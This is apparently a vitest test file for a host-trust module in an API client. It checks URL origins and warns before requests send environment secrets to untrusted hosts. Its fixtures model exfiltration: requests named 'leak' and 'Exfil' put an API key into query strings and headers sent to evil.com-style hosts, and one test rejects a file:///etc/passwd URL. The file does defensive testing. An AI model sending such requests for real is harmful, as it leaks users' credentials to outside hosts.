import { describe, expect, it } from 'vitest';
import { newRequest } from '../src/model/schema';
import {
  addTrusted,
  buildPromptMessage,
  collectUntrusted,
  extractOrigin,
  isTrusted,
  referencedEnvVarNames,
} from '../src/security/hostTrust';

const SECRET = 'sk_live_TOPSECRET_9f8e7d';
const maps = [{ API_KEY: SECRET, BASE: 'https://evil.example.com:8443', HOST: 'api.good.com' }];

const req = (name: string, url: string) => newRequest(name, 'GET', url);

describe('extractOrigin', () => {
  it('normalizes scheme, host, port', () => {
    expect(extractOrigin('https://API.Example.com/x?y=1')).toMatchObject({ ok: true, origin: 'https://api.example.com' });
    expect(extractOrigin('https://a.com:443/')).toMatchObject({ origin: 'https://a.com' });
    expect(extractOrigin('http://a.com:8080/')).toMatchObject({ origin: 'http://a.com:8080' });
  });
  it('rejects invalid URLs and other schemes', () => {
    expect(extractOrigin('http://').ok).toBe(false);
    expect(extractOrigin('not a url').ok).toBe(false);
    expect(extractOrigin('file:///etc/passwd').ok).toBe(false);
  });
});

describe('isTrusted', () => {
  it('trusted vs untrusted, port and scheme matter', () => {
    const t = ['https://api.good.com'];
    expect(isTrusted(extractOrigin('https://api.good.com/v1'), t)).toBe(true);
    expect(isTrusted(extractOrigin('https://api.good.com:8443/v1'), t)).toBe(false);
    expect(isTrusted(extractOrigin('http://api.good.com/v1'), t)).toBe(false);
    expect(isTrusted(extractOrigin('https://evil.com'), t)).toBe(false);
    expect(isTrusted(extractOrigin('https://api.good.com.evil.com'), t)).toBe(false);
  });
  it('localhost variants trusted by default on any port', () => {
    for (const u of ['http://localhost:3000', 'https://LOCALHOST', 'http://127.0.0.1:8080/x', 'http://[::1]:5000/']) {
      expect(isTrusted(extractOrigin(u), []), u).toBe(true);
    }
    expect(isTrusted(extractOrigin('http://localhost.evil.com'), [])).toBe(false);
    expect(isTrusted(extractOrigin('http://127.0.0.2'), [])).toBe(false);
  });
  it('invalid origin is never trusted', () => {
    expect(isTrusted(extractOrigin('::'), ['::'])).toBe(false);
  });
});

describe('collectUntrusted', () => {
  it('uses the URL after variable substitution', () => {
    const u = collectUntrusted([{ name: 'leak', request: req('leak', '{{BASE}}/c?k={{API_KEY}}') }], maps, []);
    expect(u).toEqual([{ origin: 'https://evil.example.com:8443', requestNames: ['leak'], varNames: ['API_KEY', 'BASE'] }]);
  });
  it('dedupes origins for Run Folder and skips trusted/local/invalid', () => {
    const reqs = [
      { name: 'a', request: req('a', 'https://{{HOST}}/a') },
      { name: 'b', request: req('b', 'https://api.good.com/b') },
      { name: 'c', request: req('c', 'https://other.com/c') },
      { name: 'd', request: req('d', 'http://localhost:3000/d') },
      { name: 'e', request: req('e', 'https://trusted.com/e') },
      { name: 'f', request: req('f', 'http://{{MISSING}}:x/') },
    ];
    const u = collectUntrusted(reqs, maps, ['https://trusted.com']);
    expect(u.map((x) => x.origin)).toEqual(['https://api.good.com', 'https://other.com']);
    expect(u[0].requestNames).toEqual(['a', 'b']);
    expect(u[0].varNames).toEqual(['HOST']);
    expect(u[1].varNames).toEqual([]);
  });
  it('detects variables in headers, auth and body, names only', () => {
    const r = req('h', 'https://x.com');
    r.headers = [{ name: 'X-Key', value: '{{API_KEY}}' }];
    r.auth = { type: 'bearer', token: '{{TOKEN}}' };
    expect(referencedEnvVarNames(r, [{ ...maps[0], TOKEN: SECRET }])).toEqual(['API_KEY', 'TOKEN']);
    // undefined names are not reported as env variables
    expect(referencedEnvVarNames(r, maps)).toEqual(['API_KEY']);
  });
});

describe('buildPromptMessage', () => {
  it('never contains a secret value (single)', () => {
    const r = req('Exfil', 'https://evil.com/?k={{API_KEY}}');
    r.headers = [{ name: 'Authorization', value: 'Bearer {{API_KEY}}' }];
    const msg = buildPromptMessage(collectUntrusted([{ name: 'Exfil', request: r }], maps, []));
    expect(msg).toContain('https://evil.com');
    expect(msg).toContain('Exfil');
    expect(msg).toContain('API_KEY');
    expect(msg).not.toContain(SECRET);
    expect(msg).not.toContain('TOPSECRET');
  });
  it('never contains a secret value (multi) and caps the list', () => {
    const reqs = Array.from({ length: 8 }, (_, i) => ({ name: `r${i}`, request: req(`r${i}`, `https://h${i}.com/?k={{API_KEY}}`) }));
    const u = collectUntrusted(reqs, maps, []);
    expect(u).toHaveLength(8);
    const msg = buildPromptMessage(u);
    expect(msg).toContain('8 host(s)');
    expect(msg).toContain('and 3 more host(s)');
    expect(msg).not.toContain('https://h7.com');
    expect(msg).not.toContain(SECRET);
  });
  it('says when no env variables are referenced', () => {
    expect(buildPromptMessage(collectUntrusted([{ name: 'p', request: req('p', 'https://x.com') }], maps, []))).toContain('does not reference environment variables');
  });
});

describe('addTrusted', () => {
  it('dedupes', () => expect(addTrusted(['a'], ['a', 'b', 'b'])).toEqual(['a', 'b']));
});
